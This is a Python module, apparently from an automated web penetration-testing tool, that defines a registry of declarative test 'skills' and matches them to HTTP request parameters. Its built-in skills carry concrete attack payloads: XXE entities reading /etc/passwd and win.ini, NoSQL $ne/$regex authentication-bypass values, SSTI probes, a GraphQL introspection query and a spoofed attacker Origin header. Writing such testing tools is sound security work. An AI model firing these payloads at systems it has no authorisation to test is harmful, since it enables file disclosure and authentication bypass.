"""
core/skill_registry.py

Modular, Declarative Pentest Skill Registry.
Decouples vulnerability detection strategies, triggers, payload synthesis,
and invariant proofs into reusable, observable testing skills.
"""

import json
import logging
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any, Dict, List, Optional, Set

logger = logging.getLogger("ai_asset_discovery.core.skill_registry")


@dataclass
class PentestSkill:
    """
    Standardized, declarative penetration testing capability.
    """
    id: str
    category: str
    name: str
    description: str
    triggers: Dict[str, Any] = field(default_factory=dict)
    # triggers schema:
    # - param_names: List[str]
    # - methods: List[str]
    # - content_types: List[str]
    # - header_keys: List[str]
    # - path_patterns: List[str]
    # - param_locations: List[str]
    # - tech_stacks: List[str]
    mutations: List[Dict[str, Any]] = field(default_factory=list)
    invariant_type: str = "generic"
    repeater_tab_prefix: str = "AI-VULN"
    severity: str = "HIGH"
    references: List[Dict[str, str]] = field(default_factory=list)

    def matches_context(
        self,
        method: str,
        path: str,
        param_name: str,
        param_value: Any,
        param_location: str,
        content_type: str = "",
        headers: Optional[Dict[str, str]] = None,
        tech_stack: str = "",
    ) -> bool:
        """Determines if the skill triggers for the current HTTP interaction context."""
        p_name = param_name.lower()
        method = method.upper()
        c_type = (content_type or "").lower()
        p_loc = (param_location or "").lower()

        t = self.triggers

        # 1. Method check
        if "methods" in t and method not in [m.upper() for m in t["methods"]]:
            return False

        # 2. Content-type check
        if "content_types" in t:
            if not any(ct.lower() in c_type for ct in t["content_types"]):
                return False

        # 3. Location check
        if "param_locations" in t:
            if p_loc not in [loc.lower() for loc in t["param_locations"]]:
                return False

        # 4. Parameter name match (if specified)
        if "param_names" in t:
            match_found = False
            for pat in t["param_names"]:
                if pat.lower() == p_name or pat.lower() in p_name:
                    match_found = True
                    break
            if not match_found:
                if "always_test_endpoints" not in t:
                    return False

        # 5. Header checks
        if "header_keys" in t and headers:
            h_low = [k.lower() for k in headers.keys()]
            if not any(hk.lower() in h_low for hk in t["header_keys"]):
                return False

        return True


class SkillRegistry:
    """
    Central repository of modular offensive security skills.
    Supports dynamic registration and context-driven matching.
    """

    _skills: Dict[str, PentestSkill] = {}

    @classmethod
    def register(cls, skill: PentestSkill) -> None:
        cls._skills[skill.id] = skill

    @classmethod
    def get(cls, skill_id: str) -> Optional[PentestSkill]:
        return cls._skills.get(skill_id)

    @classmethod
    def get_all(cls) -> List[PentestSkill]:
        return list(cls._skills.values())

    @classmethod
    def get_by_category(cls, category: str) -> List[PentestSkill]:
        cat_norm = category.upper()
        return [s for s in cls._skills.values() if s.category.upper() == cat_norm]

    @classmethod
    def load_skills_directory(cls, dir_path: str = "skills") -> int:
        """Loads and registers all YAML skill definitions from the given directory."""
        import yaml
        path = Path(dir_path)
        if not path.exists() or not path.is_dir():
            return 0

        count = 0
        for f in path.glob("*.y*ml"):
            try:
                with open(f, "r", encoding="utf-8") as yf:
                    data = yaml.safe_load(yf)
                if not data or not isinstance(data, dict) or "id" not in data:
                    continue

                skill = PentestSkill(
                    id=data["id"],
                    category=data.get("category", "GENERAL").upper(),
                    name=data.get("name", data["id"]),
                    description=data.get("description", ""),
                    triggers=data.get("triggers", {}),
                    mutations=data.get("mutations", []),
                    invariant_type=data.get("invariant_type", "generic"),
                    repeater_tab_prefix=data.get("repeater_tab_prefix", f"AI-{data.get('category', 'VULN')}"),
                    severity=data.get("severity", "HIGH"),
                    references=[
                        {"source": "WSTG", "id": data.get("wstg_id", "")},
                        {"source": "PortSwigger", "category": data.get("portswigger_category", "")},
                    ] if (data.get("wstg_id") or data.get("portswigger_category")) else [],
                )
                cls.register(skill)
                count += 1
            except Exception as e:
                logger.warning(f"[SkillRegistry] Error loading skill from {f}: {e}")

        logger.info(f"[SkillRegistry] Loaded {count} declarative skills from {dir_path}")
        return count

    @classmethod
    def match_skills(
        cls,
        method: str,
        path: str,
        param_name: str,
        param_value: Any,
        param_location: str,
        content_type: str = "",
        headers: Optional[Dict[str, str]] = None,
        tech_stack: str = "",
    ) -> List[PentestSkill]:
        """Returns all skills whose triggers match the target interaction context."""
        matched = []
        for skill in cls._skills.values():
            if skill.matches_context(
                method=method,
                path=path,
                param_name=param_name,
                param_value=param_value,
                param_location=param_location,
                content_type=content_type,
                headers=headers,
                tech_stack=tech_stack,
            ):
                matched.append(skill)
        return matched



# Initialize built-in core skills
def _register_builtin_skills():
    # 1. CORS Insecure Reflection Skill
    SkillRegistry.register(PentestSkill(
        id="skill_cors_arbitrary_origin",
        category="CORS",
        name="CORS Arbitrary Origin Reflection & Credentials Disclosure",
        description="Probes whether the server reflects arbitrary Origin headers with Access-Control-Allow-Credentials: true.",
        triggers={
            "param_names": ["origin", "api", "auth", "token", "user", "callback"],
            "param_locations": ["header", "query"],
        },
        mutations=[
            {"label": "evil_origin", "value": "https://attacker-origin.example.com", "param": "Origin", "location": "header"},
            {"label": "null_origin", "value": "null", "param": "Origin", "location": "header"},
        ],
        invariant_type="cors_invariant",
        repeater_tab_prefix="AI-CORS",
        severity="HIGH",
    ))

    # 2. XML External Entity (XXE) Injection Skill
    SkillRegistry.register(PentestSkill(
        id="skill_xxe_system_entity_file_leak",
        category="XXE",
        name="XML External Entity Local File Disclosure",
        description="Injects standard XML external entities (file:///etc/passwd, file:///c:/windows/win.ini) into XML bodies.",
        triggers={
            "content_types": ["xml", "soap", "application/xml", "text/xml"],
            "param_names": ["xml", "data", "payload", "body"],
        },
        mutations=[
            {
                "label": "xxe_posix_passwd",
                "value": '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]><stockCheck><productId>&xxe;</productId><storeId>1</storeId></stockCheck>',
            },
            {
                "label": "xxe_win_ini",
                "value": '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///c:/windows/win.ini"> ]><stockCheck><productId>&xxe;</productId><storeId>1</storeId></stockCheck>',
            },
        ],
        invariant_type="xxe_invariant",
        repeater_tab_prefix="AI-XXE",
        severity="CRITICAL",
    ))

    # 3. Server-Side Template Injection (SSTI) Skill
    SkillRegistry.register(PentestSkill(
        id="skill_ssti_arithmetic_polyglot",
        category="SSTI",
        name="SSTI Arithmetic Polyglot Evaluation",
        description="Injects arithmetic expressions into template parameters to prove server-side expression evaluation.",
        triggers={
            "param_names": ["template", "view", "name", "greeting", "preview", "msg", "content", "render"],
        },
        mutations=[
            {"label": "ssti_jinja_twig", "value": "{{7*7}}"},
            {"label": "ssti_freemarker_mako", "value": "${7*7}"},
            {"label": "ssti_erb_ruby", "value": "<%= 7*7 %>"},
        ],
        invariant_type="ssti_arithmetic",
        repeater_tab_prefix="AI-SSTI",
        severity="CRITICAL",
    ))

    # 4. GraphQL Introspection Skill
    SkillRegistry.register(PentestSkill(
        id="skill_graphql_introspection",
        category="GRAPHQL",
        name="GraphQL Full Schema Introspection",
        description="Queries __schema introspection on GraphQL endpoints to map hidden types, mutations, and queries.",
        triggers={
            "param_names": ["query", "graphql", "operationname"],
            "content_types": ["json", "graphql"],
        },
        mutations=[
            {
                "label": "introspection_query",
                "value": '{"query": "query IntrospectionQuery { __schema { queryType { name } types { name kind fields { name } } } }"}',
            }
        ],
        invariant_type="graphql_introspection",
        repeater_tab_prefix="AI-GRAPHQL",
        severity="MEDIUM",
    ))

    # 5. NoSQL Injection Skill
    SkillRegistry.register(PentestSkill(
        id="skill_nosql_operator_injection",
        category="NOSQLI",
        name="NoSQL JSON Operator Injection ($ne / $regex)",
        description="Injects MongoDB query operators ($ne, $regex) into authentication or search parameters.",
        triggers={
            "param_names": ["user", "username", "password", "token", "search", "filter", "id"],
        },
        mutations=[
            {"label": "nosql_ne_true", "value": '{"$ne": null}'},
            {"label": "nosql_regex_all", "value": '{"$regex": ".*"}'},
        ],
        invariant_type="nosqli_differential",
        repeater_tab_prefix="AI-NOSQLI",
        severity="CRITICAL",
    ))


_register_builtin_skills()
SkillRegistry.load_skills_directory("skills")
